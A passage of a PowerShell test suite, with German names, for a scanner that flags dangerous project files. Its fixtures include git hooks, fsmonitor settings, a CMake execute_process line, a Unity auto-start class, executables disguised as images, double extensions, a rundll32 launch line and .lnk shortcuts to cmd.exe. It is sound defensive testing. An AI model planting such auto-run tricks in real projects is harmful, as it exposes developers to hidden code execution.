        $beispiel = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.git\hooks\pre-push.sample' -Zeilen @('#!/bin/sh', 'echo test')
        $module = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.gitmodules' -Zeilen @('[submodule "lib"]', "`tpath = lib", "`turl = file:///C:/example/lib")
        $attribute = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.gitattributes' -Zeilen @('* text=auto', '*.png filter=lfs diff=lfs merge=lfs -text', '*.dat filter=umwandeln')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $k = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $konfig
        Assert-WaechterGleich 2 $k.Count ('Funde in .git\config: ' + (Get-TestProjekteUebersicht -Funde $k))
        $fs = $null
        foreach ($x in $k) { Assert-WaechterGleich 'Hoch' $x.Schwere ('Schwere ' + $x.Name); if ($x.Name -eq 'core.fsmonitor') { $fs = $x } }
        Assert-WaechterWahr ($null -ne $fs) 'core.fsmonitor gemeldet'
        Assert-WaechterGleich 3 $fs.Zeile 'Zeile fsmonitor'
        $h = Get-TestProjekteFund -Funde $scan.Funde -Pfad $hook -Kategorie 'Git-Hook'
        Assert-WaechterGleich 'Hoch' $h.Schwere 'aktiver Hook'
        Assert-WaechterGleich 'Datei' $h.Aktion.Typ 'Hook: ganze Datei in Quarantaene'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $beispiel).Count '.sample ist kein Fund'
        $m = Get-TestProjekteFund -Funde $scan.Funde -Pfad $module -Kategorie 'Git-Konfiguration'
        Assert-WaechterGleich 'Hoch' $m.Schwere 'Untermodul mit file://'
        $a = Get-TestProjekteFund -Funde $scan.Funde -Pfad $attribute -Kategorie 'Git-Konfiguration'
        Assert-WaechterGleich 'Mittel' $a.Schwere 'Filter (ohne git-lfs)'
        Assert-WaechterGleich 3 $a.Zeile 'nur die Zeile mit dem fremden Filter'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $fs) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        $neu = [System.IO.File]::ReadAllText($konfig)
        Assert-WaechterFalsch $neu.Contains('fsmonitor') 'fsmonitor-Zeile entfernt'
        Assert-WaechterWahr ($neu.Contains('[remote "origin"]') -and $neu.Contains('repositoryformatversion')) 'Rest der Konfiguration bleibt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C9 Build-Skripte: CMake execute_process Hoch, Unity InitializeOnLoad mit Process.Start, harmlose Gradle/CMake still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $t = Get-TestProjekteTeile
        $cmake = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'CMakeLists.txt' -Zeilen @(
            'cmake_minimum_required(VERSION 3.20)'
            'project(Beispiel CXX)'
            ('execute_process(COMMAND ' + $t.Versteckt + ')')
            'add_executable(beispiel main.cpp)'
            'add_custom_command(TARGET beispiel POST_BUILD COMMAND ${CMAKE_COMMAND} -E copy_if_different daten.txt $<TARGET_FILE_DIR:beispiel>)'
        )
        $unity = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Assets\Editor\Autostart.cs' -Zeilen @(
            'using UnityEditor;'
            'using System.Diagnostics;'
            ''
            '[InitializeOnLoad]'
            'public static class Autostart'
            '{'
            '    static Autostart() { Process.Start("notepad.exe", "liesmich.txt"); }'
            '}'
        )
        $unityHarmlos = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Assets\Editor\Hinweis.cs' -Zeilen @(
            'using UnityEditor;'
            '[InitializeOnLoad]'
            'public static class Hinweis { static Hinweis() { UnityEngine.Debug.Log("geladen"); } }'
        )
        $gradle = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'build.gradle' -Zeilen @("task hallo(type: Exec) { commandLine 'cmd', '/c', 'echo', 'test' }")
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $c = Get-TestProjekteFund -Funde $scan.Funde -Pfad $cmake -Kategorie 'Build-Skript'
        Assert-WaechterGleich 'Hoch' $c.Schwere 'execute_process laeuft beim Konfigurieren (+1, hoechstens Hoch)'
        Assert-WaechterGleich 3 $c.Zeile 'Zeile execute_process'
        $e = Get-TestProjekteFund -Funde $scan.Funde -Pfad $unity -Kategorie 'Editor-Autostart'
        Assert-WaechterGleich 'Mittel' $e.Schwere 'InitializeOnLoad + Process.Start'
        Assert-WaechterGleich 4 $e.Zeile 'Zeile des Attributs'
        Assert-WaechterGleich 'Datei' $e.Aktion.Typ 'Aktion ganze Datei'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $unityHarmlos).Count 'InitializeOnLoad ohne Programmstart ist normal'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $gradle).Count 'Gradle-Exec ohne Merkmale ist normal'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C10 Programme: getarntes .png Hoch, benutzte .dat Kritisch, doppelte Endung Hoch, unsigniert Niedrig, echtes PNG still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $pe = Get-TestProjektePeBytes
        $bild = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'bild.png' -Bytes $pe
        $helfer = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'helfer.dat' -Bytes $pe
        $doppelt = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'rechnung.pdf.exe' -Bytes $pe
        $werkzeug = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'werkzeug.exe' -Bytes $pe
        $logo = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'logo.png' -Bytes (Get-TestProjektePngBytes)
        $null = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'install.bat' -Zeilen @('@echo off', 'rundll32 helfer.dat,Start')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $b = Get-TestProjekteFund -Funde $scan.Funde -Pfad $bild -Kategorie 'Binaerdatei'
        Assert-WaechterGleich 'Hoch' $b.Schwere 'Programm als Bild getarnt'
        Assert-WaechterGleich 'Datei' $b.Aktion.Typ 'Aktion ganze Datei'
        $h = Get-TestProjekteFund -Funde $scan.Funde -Pfad $helfer -Kategorie 'Binaerdatei'
        Assert-WaechterGleich 'Kritisch' $h.Schwere 'getarntes Programm, das ein Skript benutzt'
        $d = Get-TestProjekteFund -Funde $scan.Funde -Pfad $doppelt -Kategorie 'Binaerdatei'
        Assert-WaechterGleich 'Hoch' $d.Schwere 'doppelte Endung'
        $w = Get-TestProjekteFund -Funde $scan.Funde -Pfad $werkzeug -Kategorie 'Binaerdatei'
        Assert-WaechterGleich 'Niedrig' $w.Schwere 'unsigniertes Programm'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $logo).Count 'echtes PNG ist kein Fund'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

function Get-TestProjekteCMakeBin {
    param([AllowNull()][string]$Pdb, [switch]$OhneMarker)
    $ms = New-Object System.IO.MemoryStream
    try {
        $pe = Get-TestProjektePeBytes
        $ms.Write($pe, 0, $pe.Length)
        if (-not $OhneMarker) { $m = [System.Text.Encoding]::ASCII.GetBytes('INFO:sizeof_dptr[00000008]'); $ms.Write($m, 0, $m.Length) }
        $ms.Write([byte[]]::new(16), 0, 16)
        if ($Pdb) {
            $r = [System.Text.Encoding]::ASCII.GetBytes('RSDS'); $ms.Write($r, 0, 4)
            $g = [byte[]]::new(20); for ($i = 0; $i -lt 20; $i++) { $g[$i] = [byte](33 + $i) }; $ms.Write($g, 0, 20)
            $p = [System.Text.Encoding]::UTF8.GetBytes($Pdb); $ms.Write($p, 0, $p.Length); $ms.WriteByte(0)
        }
        $ms.Write([byte[]]::new(16), 0, 16)
        return ,$ms.ToArray()
    } finally { $ms.Dispose() }
}

function Write-TestProjekteCMakeCache {
    param([Parameter(Mandatory = $true)][string]$Ordner, [Parameter(Mandatory = $true)][string]$CacheDir)
    return (Write-TestProjekteDatei -Ordner $Ordner -Name 'CMakeCache.txt' -Zeilen @('# This is the CMakeCache file.', 'CMAKE_BUILD_TYPE:STRING=Debug',
        ('CMAKE_CACHEFILE_DIR:INTERNAL=' + $CacheDir), 'CMAKE_HOME_DIRECTORY:INTERNAL=C:/example/quelle'))
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C10 CMake-Ausgaben: eigener Build-Ordner still, fremder Info/Niedrig je Profil, ohne Marker/Cache Hoch, Get-ProjektCMakeEinstufung' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $fremd = 'C:/Users/Beispiel/quelle/b'
        $b1 = [System.IO.Path]::Combine($u.Projekt, 'b1')
        $null = Write-TestProjekteCMakeCache -Ordner $b1 -CacheDir ($b1.Replace('\', '/').ToUpperInvariant())
        $still = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($b1, 'CMakeFiles\3.28.1')) -Name 'CMakeDetermineCompilerABI_C.bin' -Bytes (Get-TestProjekteCMakeBin -Pdb ($fremd + '/CMakeFiles/x/cmTC.pdb'))
        $b2 = [System.IO.Path]::Combine($u.Projekt, 'b2')
        $null = Write-TestProjekteCMakeCache -Ordner $b2 -CacheDir $fremd
        $kopie = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($b2, 'CMakeFiles\3.28.1')) -Name 'CMakeDetermineCompilerABI_CXX.bin' -Bytes (Get-TestProjekteCMakeBin -Pdb ($fremd + '/CMakeFiles/CMakeScratch/T/cmTC.pdb'))
        $ohneMarker = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($b2, 'CMakeFiles\3.28.1')) -Name 'CMakeDetermineCompilerABI_C.bin' -Bytes (Get-TestProjekteCMakeBin -Pdb ($fremd + '/CMakeFiles/x/cmTC.pdb') -OhneMarker)
        $pdbWoanders = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($b2, 'CMakeFiles')) -Name 'werkzeug.bin' -Bytes (Get-TestProjekteCMakeBin -Pdb ($fremd + 'X/w.pdb'))
        $b3 = [System.IO.Path]::Combine($u.Projekt, 'b3')
        $ohneCache = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($b3, 'CMakeFiles')) -Name 'CMakeDetermineCompilerABI_C.bin' -Bytes (Get-TestProjekteCMakeBin -Pdb ($fremd + '/CMakeFiles/x/cmTC.pdb'))
        $b4 = [System.IO.Path]::Combine($u.Projekt, 'b4')
        $null = Write-TestProjekteCMakeCache -Ordner $b4 -CacheDir ($u.Projekt.Replace('\', '/') + '/b' + [char]0x00AD + '4')
        $trenn = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($b4, 'CMakeFiles')) -Name 'x.bin' -Bytes (Get-TestProjekteCMakeBin -Pdb $null)

        & {
            function Get-ProjektProfilOrdner { $l = [System.Collections.Generic.List[string]]::new(); $l.Add('C:\Users\Beispiel'); return ,$l }
            Assert-WaechterWahr ($null -eq (Get-ProjektCMakeEinstufung -Pfad ([System.IO.Path]::Combine($u.Projekt, 'a.bin')))) 'ausserhalb von CMakeFiles: $null'
            Assert-TestProjekteText 'Still' ([string](Get-ProjektCMakeEinstufung -Pfad $still).Stufe) 'eigener Build-Ordner'
            Assert-TestProjekteText 'Still' ([string](Get-ProjektCMakeEinstufung -Pfad $still.Replace('\', '/')).Stufe) 'eigener Build-Ordner mit /'
            $e = Get-ProjektCMakeEinstufung -Pfad $kopie
            Assert-TestProjekteText 'Info' ([string]$e.Stufe) 'fremder Build-Ordner im registrierten Profil'
            Assert-WaechterWahr ($e.AbiMarker -and $e.ImProfil) 'Marker und Profil erkannt'
            Assert-TestProjekteText 'Info' ([string](Get-ProjektCMakeEinstufung -Pfad $kopie -Bytes ([System.IO.File]::ReadAllBytes($kopie))).Stufe) 'mit -Bytes'
            Assert-TestProjekteText 'Fund' ([string](Get-ProjektCMakeEinstufung -Pfad $ohneMarker).Stufe) 'ohne Marker'
            Assert-TestProjekteText 'Fund' ([string](Get-ProjektCMakeEinstufung -Pfad $pdbWoanders).Stufe) 'PDB nur mit gleichem Praefix'
            Assert-TestProjekteText 'Fund' ([string](Get-ProjektCMakeEinstufung -Pfad $ohneCache).Stufe) 'ohne CMakeCache.txt'
            Assert-TestProjekteText 'Fund' ([string](Get-ProjektCMakeEinstufung -Pfad $trenn).Stufe) 'weicher Trennstrich'
        }
        & {
            function Get-ProjektProfilOrdner { $l = [System.Collections.Generic.List[string]]::new(); $l.Add('C:\Users\Beispie'); return ,$l }
            Assert-TestProjekteText 'Niedrig' ([string](Get-ProjektCMakeEinstufung -Pfad $kopie).Stufe) 'Profil nur als Praefix ohne Trenner'
        }

        & {
            function Get-ProjektProfilOrdner { $l = [System.Collections.Generic.List[string]]::new(); $l.Add('C:\Users\Beispiel'); return ,$l }
            $scan = Invoke-TestProjekteScan -Umgebung $u
            Test-TestProjekteAlleGueltig -Funde $scan.Funde
            Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $still).Count ('eigener Build-Ordner still: ' + (Get-TestProjekteUebersicht -Funde $scan.Funde))
            $i = Get-TestProjekteFund -Funde $scan.Funde -Pfad $kopie -Kategorie 'Binaerdatei'
            Assert-TestProjekteText 'Info' ([string]$i.Schwere) 'fremder Build-Ordner, Profil registriert'
            Assert-TestProjekteText 'Keine' ([string]$i.Aktion.Typ) 'Info ohne Aktion'
            foreach ($p in @($ohneMarker, $pdbWoanders, $ohneCache, $trenn)) {
                $h = Get-TestProjekteFund -Funde $scan.Funde -Pfad $p -Kategorie 'Binaerdatei'
                Assert-TestProjekteText 'Hoch' ([string]$h.Schwere) ('bleibt Hoch: ' + [System.IO.Path]::GetFileName($p))
            }
        }
        & {
            function Get-ProjektProfilOrdner { return ,([System.Collections.Generic.List[string]]::new()) }
            $scan = Invoke-TestProjekteScan -Umgebung $u
            $n = Get-TestProjekteFund -Funde $scan.Funde -Pfad $kopie -Kategorie 'Binaerdatei'
            Assert-TestProjekteText 'Niedrig' ([string]$n.Schwere) 'fremder Build-Ordner, Profil fremd'
            Assert-TestProjekteText 'Datei' ([string]$n.Aktion.Typ) 'Niedrig mit Aktion Datei'
        }
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C10 WDK-Regel: testsignierter Treiber aus dem eigenen Treiberprojekt Info; anderer Ort, anderes Zertifikat, veraendert oder versteckt behaelt die Schwere' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $o = [System.StringComparison]::Ordinal
        $q = $u.Projekt
        $ns = 'http://schemas.microsoft.com/developer/msbuild/2003'
        $kopf = @('<?xml version="1.0" encoding="utf-8"?>', ('<Project DefaultTargets="Build" ToolsVersion="17.0" xmlns="' + $ns + '">'))
        $bedingung = '  <PropertyGroup Condition="''$(Configuration)|$(Platform)''==''Debug|x64''" Label="Configuration">'
        $null = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($q, 'Treiber')) -Name 'Treiber.vcxproj' -Zeilen ($kopf + @(
            $bedingung, '    <TargetVersion>Windows10</TargetVersion>', '    <ConfigurationType>Driver</ConfigurationType>', '    <DriverType>KMDF</DriverType>'
            '    <PlatformToolset>WindowsKernelModeDriver10.0</PlatformToolset>', '  </PropertyGroup>', '</Project>'))
        $null = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($q, 'Andere\App')) -Name 'App.vcxproj' -Zeilen ($kopf + @(
            $bedingung, '    <ProjectName>DriverTool</ProjectName>', '    <ConfigurationType>Application</ConfigurationType>', '    <PlatformToolset>v143</PlatformToolset>', '  </PropertyGroup>', '</Project>'))
        $null = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($q, 'Kommentar')) -Name 'Kommentar.vcxproj' -Zeilen ($kopf + @(
            $bedingung, '    <!-- <ConfigurationType>Driver</ConfigurationType> -->', '    <ConfigurationType>Application</ConfigurationType>', '  </PropertyGroup>', '</Project>'))
        $pe = Get-TestProjektePeBytes
        $p = @{}
        $p.Mappe     = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'x64\Debug')) -Name 'Treiber.sys' -Bytes $pe
        $p.Paket     = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'x64\Debug\Treiber')) -Name 'Paket.sys' -Bytes $pe
        $p.Projekt   = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'Treiber\x64\Release')) -Name 'Zwischen.sys' -Bytes $pe
        $p.Win32     = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'Debug')) -Name 'Treiber32.sys' -Bytes $pe
        $p.Veraendert = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'x64\Debug')) -Name 'Veraendert.sys' -Bytes $pe
        $p.Fremd     = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'x64\Debug')) -Name 'Fremd.sys' -Bytes $pe
        $p.Aussteller = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'x64\Debug')) -Name 'Aussteller.sys' -Bytes $pe
        $p.Versteckt = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'x64\Debug')) -Name 'Versteckt.sys' -Bytes $pe
        $p.Unsigniert = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'x64\Debug')) -Name 'Unsigniert.sys' -Bytes $pe
        $p.Quelle    = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'Treiber\src')) -Name 'Quelle.sys' -Bytes $pe
        $p.App       = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'Andere\App\x64\Debug')) -Name 'App.sys' -Bytes $pe
        $p.Kommentar = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'Kommentar\x64\Debug')) -Name 'K.sys' -Bytes $pe
        $p.Dll       = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($q, 'Treiber\werkzeug')) -Name 'Hilfe.dll' -Bytes $pe
        [System.IO.File]::SetAttributes($p.Versteckt, [System.IO.FileAttributes]::Hidden)
        $erwartet = [ordered]@{
            Mappe = 'Info'; Paket = 'Info'; Projekt = 'Info'; Win32 = 'Info'
            Veraendert = 'Mittel'; Fremd = 'Mittel'; Aussteller = 'Mittel'; Versteckt = 'Hoch'; Unsigniert = 'Niedrig'
            Quelle = 'Mittel'; App = 'Mittel'; Kommentar = 'Mittel'; Dll = 'Mittel'
        }
        & {
            function Get-WaechterSignatur {
                param([string]$Pfad, [switch]$AuchSkripte)
                $wdk = 'CN="WDKTestCert tester,133000000000000000"'
                $name = [System.IO.Path]::GetFileName($Pfad)
                $s = [pscustomobject]@{ Pfad = $Pfad; Status = 'Ungueltig'; StatusRoh = 'UnknownError'; Signierer = $wdk; SigniererCN = 'WDKTestCert tester,133000000000000000'
                    Aussteller = $wdk; Typ = 'Authenticode'; IstMicrosoft = $false; IstBekannt = $false; IstGueltig = $false; NichtGeprueft = $false; Grund = $null }
                if ([string]::Equals($name, 'Veraendert.sys', [System.StringComparison]::Ordinal)) { $s.Status = 'Manipuliert'; $s.StatusRoh = 'HashMismatch' }
                elseif ([string]::Equals($name, 'Fremd.sys', [System.StringComparison]::Ordinal)) { $s.Signierer = 'CN=Fremde Firma'; $s.Aussteller = 'CN=Fremde Firma'; $s.SigniererCN = 'Fremde Firma'; $s.Status = 'NichtVertrauenswuerdig' }
                elseif ([string]::Equals($name, 'Aussteller.sys', [System.StringComparison]::Ordinal)) { $s.Aussteller = 'CN=Beispiel CA' }
                elseif ([string]::Equals($name, 'Unsigniert.sys', [System.StringComparison]::Ordinal)) { $s.Status = 'Unsigniert'; $s.StatusRoh = 'NotSigned'; $s.Signierer = $null; $s.Aussteller = $null; $s.SigniererCN = $null }
                return $s
            }
            $scan = Invoke-TestProjekteScan -Umgebung $u
            Test-TestProjekteAlleGueltig -Funde $scan.Funde
            foreach ($k in $erwartet.Keys) {
                $alle = [System.Collections.Generic.List[object]]::new()
                foreach ($f in (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $p[$k])) { if ([string]::Equals([string]$f.Kategorie, 'Binaerdatei', $o)) { $alle.Add($f) } }
                Assert-WaechterGleich 1 $alle.Count ($k + ': genau ein Fund. Alle: ' + (Get-TestProjekteUebersicht -Funde $scan.Funde))
                $f = $alle[0]
                Assert-WaechterGleichExakt $erwartet[$k] ([string]$f.Schwere) ($k + ': Schwere')
                if ([string]::Equals($erwartet[$k], 'Info', $o)) {
                    Assert-WaechterEnthaelt $f.Indikatoren 'treiber-testsigniert' ($k + ': Indikator')
                    Assert-WaechterWahr ($null -eq $f.Aktion -or [string]::Equals([string]$f.Aktion.Typ, 'Keine', $o)) ($k + ': Info ohne Aktion')
                    Assert-WaechterWahr ([string]$f.Daten.TreiberProjekt).EndsWith('\Treiber', [System.StringComparison]::OrdinalIgnoreCase) ($k + ': Treiberprojekt genannt: ' + [string]$f.Daten.TreiberProjekt)
                } else {
                    Assert-WaechterFalsch ([string]::Join(',', @($f.Indikatoren))).Contains('treiber-testsigniert') ($k + ': kein WDK-Indikator')
                    Assert-TestProjekteText 'Datei' ([string]$f.Aktion.Typ) ($k + ': Quarantaene moeglich')
                }
            }
        }
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C11 Verknuepfungen: .lnk auf cmd.exe Hoch, mit doppelter Endung Kritisch, .url auf Datei Mittel, normale Links still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $cmd = [System.IO.Path]::Combine([Environment]::SystemDirectory, 'cmd.exe')
        $lnk = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'Anleitung.lnk' -Bytes (Get-TestProjekteLnkBytes -Ziel $cmd -Argumente '/c echo test')
        $lnk2 = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'Rechnung.pdf.lnk' -Bytes (Get-TestProjekteLnkBytes -Ziel $cmd -Argumente '/c echo test')
        $notiz = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'Notiz.lnk' -Bytes (Get-TestProjekteLnkBytes -Ziel ([System.IO.Path]::Combine([Environment]::GetFolderPath('Windows'), 'notepad.exe')))
        $url = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Hilfe.url' -Zeilen @('[InternetShortcut]', 'URL=file:///C:/example/hilfe.txt')
        $web = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Webseite.url' -Zeilen @('[InternetShortcut]', 'URL=https://example.invalid/')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $lnk -Kategorie 'Verknuepfung'
        Assert-WaechterGleich 'Hoch' $f.Schwere 'Verknuepfung startet cmd'
        Assert-WaechterGleich $cmd ([string]$f.Daten.Ziel) 'Ziel aus der .lnk gelesen'
        Assert-WaechterWahr ([string]$f.Wert).Contains('/c echo test') 'Argumente gelesen'
        $f2 = Get-TestProjekteFund -Funde $scan.Funde -Pfad $lnk2 -Kategorie 'Verknuepfung'
        Assert-WaechterGleich 'Kritisch' $f2.Schwere 'doppelte Endung .pdf.lnk'
        $g = Get-TestProjekteFund -Funde $scan.Funde -Pfad $url -Kategorie 'Verknuepfung'
        Assert-WaechterGleich 'Mittel' $g.Schwere '.url auf lokale Datei'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $notiz).Count 'Verknuepfung auf Notepad ist normal'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $web).Count 'Webseiten-Link ist normal'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Gesperrtes Programm und gesperrte .lnk -> Warnung statt stillem Auslassen; grosse .lnk (angehaengte Daten) wird geprueft' -Skript {
    $u = New-TestProjekteUmgebung
    $sperren = [System.Collections.Generic.List[object]]::new()
    try {
        $t = Get-TestProjekteTeile
        $cmd = [System.IO.Path]::Combine([Environment]::SystemDirectory, 'cmd.exe')
        $lnkBytes = Get-TestProjekteLnkBytes -Ziel $cmd -Argumente '/c echo test'
        $exe = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'werkzeug.exe' -Bytes (Get-TestProjektePeBytes)
        $lnk = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'Anleitung.lnk' -Bytes $lnkBytes
        $grossBytes = [byte[]]::new($lnkBytes.Length + 1536KB)
        [Array]::Copy($lnkBytes, $grossBytes, $lnkBytes.Length)
        $gross = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'Gross.lnk' -Bytes $grossBytes
        $start = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'start.bat' -Zeilen @('@echo off', $t.Versteckt)
        foreach ($x in @($exe, $lnk)) { $sperren.Add([System.IO.File]::Open($x, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Read, [System.IO.FileShare]::None)) }
        $s = Invoke-TestProjekteMitLog -Umgebung $u
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $s.Funde -Pfad $exe).Count 'gesperrtes Programm: kein Fund'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $s.Funde -Pfad $lnk).Count 'gesperrte Verknuepfung: kein Fund'
        Assert-WaechterWahr (Test-TestProjekteLog -Log $s.Log -Teil 'Programmkopf lesen (C10)') ('Warnung C10: ' + ($s.Log -join ' | '))
        Assert-WaechterWahr (Test-TestProjekteLog -Log $s.Log -Teil 'Verknuepfung lesen (C11)') ('Warnung C11: ' + ($s.Log -join ' | '))
        $null = Get-TestProjekteFund -Funde $s.Funde -Pfad $start -Kategorie 'Skriptdatei'
        $g = Get-TestProjekteFund -Funde $s.Funde -Pfad $gross -Kategorie 'Verknuepfung'
        Assert-WaechterGleich 'Hoch' $g.Schwere 'grosse .lnk wird gelesen'
        foreach ($h in $sperren) { $h.Dispose() }
        $sperren.Clear()
        $s2 = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $s2.Funde
        $null = Get-TestProjekteFund -Funde $s2.Funde -Pfad $exe -Kategorie 'Binaerdatei'
        $null = Get-TestProjekteFund -Funde $s2.Funde -Pfad $lnk -Kategorie 'Verknuepfung'
    } finally {
        foreach ($h in $sperren) { $h.Dispose() }
        Remove-WaechterTestOrdner -Pfad $u.Wurzel
    }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Sauberes Projekt: typische Projektdateien ohne Fund, Scan veraendert nichts' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $o = $u.Projekt
        $ns = 'http://schemas.microsoft.com/developer/msbuild/2003'
        $null = Write-TestProjekteDatei -Ordner $o -Name 'App.vcxproj' -Zeilen @(
            ('<Project DefaultTargets="Build" xmlns="' + $ns + '">')
            '  <ItemDefinitionGroup>'
            '    <PostBuildEvent><Command>xcopy /y /d "$(OutDir)*.dll" "$(SolutionDir)bin\"</Command></PostBuildEvent>'
            '  </ItemDefinitionGroup>'
            '</Project>'
        )
        $null = Write-TestProjekteDatei -Ordner $o -Name 'Werkzeug.csproj' -Zeilen @(
            '<Project Sdk="Microsoft.NET.Sdk">'
            '  <Target Name="Vorher" BeforeTargets="Build"><Exec Command="dotnet tool restore" /></Target>'
            '</Project>'
        )
        $null = Write-TestProjekteDatei -Ordner $o -Name 'Program.cs' -Zeilen @('using System.Diagnostics;', 'class Program { static void Main() { Process.Start("notepad.exe"); } }')
        $null = Write-TestProjekteDatei -Ordner $o -Name 'package.json' -Zeilen @('{ "name": "beispiel", "scripts": { "build": "tsc -p .", "test": "jest", "prepare": "husky install" } }')
        $null = Write-TestProjekteDatei -Ordner $o -Name 'node_modules\paket-x\package.json' -Zeilen @('{ "name": "paket-x", "scripts": { "install": "node-gyp rebuild" } }')
        $null = Write-TestProjekteDatei -Ordner $o -Name '.vscode\tasks.json' -Zeilen @('{ "version": "2.0.0", "tasks": [ { "label": "bauen", "type": "shell", "command": "dotnet build" } ] }')
        $null = Write-TestProjekteDatei -Ordner $o -Name '.vscode\settings.json' -Zeilen @(
            '{'
            '  // Projekt-Einstellungen'
            '  "python.defaultInterpreterPath": ".venv/Scripts/python.exe",'
            '  "typescript.tsdk": "node_modules/typescript/lib",'
            '  "editor.tabSize": 4,'
            '}'
        )
        $null = Write-TestProjekteDatei -Ordner $o -Name 'main.py' -Zeilen @('import subprocess', 'def status():', '    return subprocess.run(["git", "status"], check=False)')
        $null = Write-TestProjekteDatei -Ordner $o -Name 'requirements.txt' -Zeilen @('requests==2.31.0', 'numpy>=1.26')
        $null = Write-TestProjekteDatei -Ordner $o -Name 'CMakeLists.txt' -Zeilen @(
            'cmake_minimum_required(VERSION 3.20)'
            'project(Beispiel CXX)'
            'add_executable(beispiel main.cpp)'
            'add_custom_command(TARGET beispiel POST_BUILD COMMAND ${CMAKE_COMMAND} -E copy_if_different daten.txt $<TARGET_FILE_DIR:beispiel>)'
        )
        $null = Write-TestProjekteDatei -Ordner $o -Name 'tools\install.ps1' -Zeilen @('Invoke-WebRequest -Uri https://example.invalid/tool.zip -OutFile tool.zip', 'Expand-Archive -LiteralPath tool.zip -DestinationPath tools')
        $null = Write-TestProjekteDatei -Ordner $o -Name '.gitattributes' -Zeilen @('* text=auto', '*.png filter=lfs diff=lfs merge=lfs -text')
